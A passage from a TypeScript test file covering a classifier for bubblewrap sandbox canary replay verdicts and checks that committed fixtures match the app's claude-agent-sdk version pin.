      classifyOuterWrapReplayVerdict({
        bwrapExitCode: 0,
        bwrapStdout: "elevation=privileged\nisolation_ok\n",
      }),
    ).toEqual({ verdict: "pass", reason: "ok" });
  });

  it("exit 0 + isolation_ok + elevation=userns ⇒ sandbox_broken wrong_elevation_userns (a green on the wrong mechanism is not a pass)", () => {
    expect(
      classifyOuterWrapReplayVerdict({
        bwrapExitCode: 0,
        bwrapStdout: "elevation=userns\nisolation_ok\n",
      }),
    ).toEqual({ verdict: "sandbox_broken", reason: "wrong_elevation_userns" });
  });

  it("exit 0 + isolation_ok WITHOUT an elevation marker ⇒ sandbox_broken wrong_elevation_unreported (a drifted payload cannot green)", () => {
    expect(
      classifyOuterWrapReplayVerdict({ bwrapExitCode: 0, bwrapStdout: "isolation_ok\n" }),
    ).toEqual({ verdict: "sandbox_broken", reason: "wrong_elevation_unreported" });
  });

  it("bwrap-shim refusal marker ⇒ sandbox_broken bwrap_shim_refused", () => {
    expect(
      classifyOuterWrapReplayVerdict({
        bwrapExitCode: 65,
        bwrapStderr: "bwrap-shim: refusing CLONE_NEWUSER argv",
      }),
    ).toEqual({
      verdict: "sandbox_broken",
      reason: "bwrap_shim_refused",
      detail: "bwrap-shim: refusing CLONE_NEWUSER argv",
    });
  });

  it("payload FAIL markers ⇒ sandbox_broken isolation_probe_failed (a realized violation, never infra)", () => {
    expect(
      classifyOuterWrapReplayVerdict({
        bwrapExitCode: 1,
        bwrapStdout: "FAIL: sibling /r/workspaces/ws-bbbb exists inside the wrap\nisolation_fail\n",
      }),
    ).toEqual({ verdict: "sandbox_broken", reason: "isolation_probe_failed" });
  });

  it('bwrap stderr "Operation not permitted" ⇒ sandbox_broken (file-cap posture regressed)', () => {
    expect(
      classifyOuterWrapReplayVerdict({
        bwrapExitCode: 1,
        bwrapStderr: "bwrap: Can't mount /usr: Operation not permitted",
      }),
    ).toEqual({ verdict: "sandbox_broken", reason: "bwrap_operation_not_permitted" });
  });

  it("spawn ENOENT ⇒ canary_infra_error (do NOT roll back)", () => {
    expect(
      classifyOuterWrapReplayVerdict({ spawnErrorCode: "ENOENT" }),
    ).toEqual({ verdict: "canary_infra_error", reason: "bwrap_spawn_enoent" });
  });

  it("exit 0 without the probe verdict ⇒ canary_infra_error probe_output_missing (a vacuous green is not a pass)", () => {
    expect(
      classifyOuterWrapReplayVerdict({ bwrapExitCode: 0, bwrapStdout: "" }),
    ).toEqual({ verdict: "canary_infra_error", reason: "probe_output_missing" });
  });

  it("unattributed non-zero ⇒ canary_infra_error, not sandbox_broken", () => {
    expect(
      classifyOuterWrapReplayVerdict({ bwrapExitCode: 2, bwrapStderr: "something odd" }),
    ).toEqual({ verdict: "canary_infra_error", reason: "bwrap_exit_2" });
  });
});

// The committed fixture's sdkVersion is what `--replay` emits into the deploy
// logs (runReplay's verdict) and what the soak surface reports, but `--verify`
// compares only the argv — so a fixture left at an old SDK version after a pin
// bump would keep reporting the old version as the one the canary proved
// (#12514 review). Tie it to the app's SDK pin. A range pin (`^0.3.354`) can
// never equal a captured exact version, so it reds through the sdkVersion check.
const SDK = "@anthropic-ai/claude-agent-sdk";

function fixtureSdkPinViolation(
  fixture: Record<string, unknown>,
  pkg: { dependencies?: Record<string, string> },
): string | null {
  const pin = pkg.dependencies?.[SDK];
  if (fixture.sdkPackage !== SDK) return `fixture sdkPackage is ${String(fixture.sdkPackage)}, not ${SDK}`;
  if (typeof fixture.sdkVersion !== "string" || fixture.sdkVersion !== pin) {
    return `fixture sdkVersion is ${String(fixture.sdkVersion)} but package.json pins ${SDK}@${pin}: re-capture the fixture (--capture), never hand-edit it`;
  }
  return null;
}

describe("committed fixture sdkVersion equals the claude-agent-sdk pin (#12514)", () => {
  const pkgOf = (v: string) => ({ dependencies: { [SDK]: v } });

  it("positive control: a stale, missing or foreign-package fixture is refused", () => {
    expect(fixtureSdkPinViolation({ sdkPackage: SDK, sdkVersion: "0.3.354" }, pkgOf("0.3.354"))).toBeNull();
    expect(fixtureSdkPinViolation({ sdkPackage: SDK, sdkVersion: "0.3.311" }, pkgOf("0.3.354"))).toMatch(/0\.3\.311/);
    expect(fixtureSdkPinViolation({ sdkPackage: SDK }, pkgOf("0.3.354"))).toMatch(/sdkVersion/);
    expect(
      fixtureSdkPinViolation({ sdkPackage: "@anthropic-ai/claude-code", sdkVersion: "0.3.354" }, pkgOf("0.3.354")),
    ).toMatch(/sdkPackage/);
  });

  it("infra/sandbox-canary-argv.json sdkVersion == package.json's claude-agent-sdk pin", () => {
    const fixture = JSON.parse(
      readFileSync(fileURLToPath(new URL("../infra/sandbox-canary-argv.json", import.meta.url)), "utf8"),
    );
    const pkg = JSON.parse(readFileSync(fileURLToPath(new URL("../package.json", import.meta.url)), "utf8"));
    expect(fixture.status, "the committed fixture is a real capture").toBe("captured");
    expect(fixtureSdkPinViolation(fixture, pkg)).toBeNull();
  });

  it("infra/sandbox-captured-calls.json carries the same pin", () => {
    const calls = JSON.parse(readFileSync(fileURLToPath(new URL("../infra/sandbox-captured-calls.json", import.meta.url)), "utf8"));
    const pkg = JSON.parse(readFileSync(fileURLToPath(new URL("../package.json", import.meta.url)), "utf8"));
    expect(fixtureSdkPinViolation(calls, pkg)).toBeNull();
  });
});
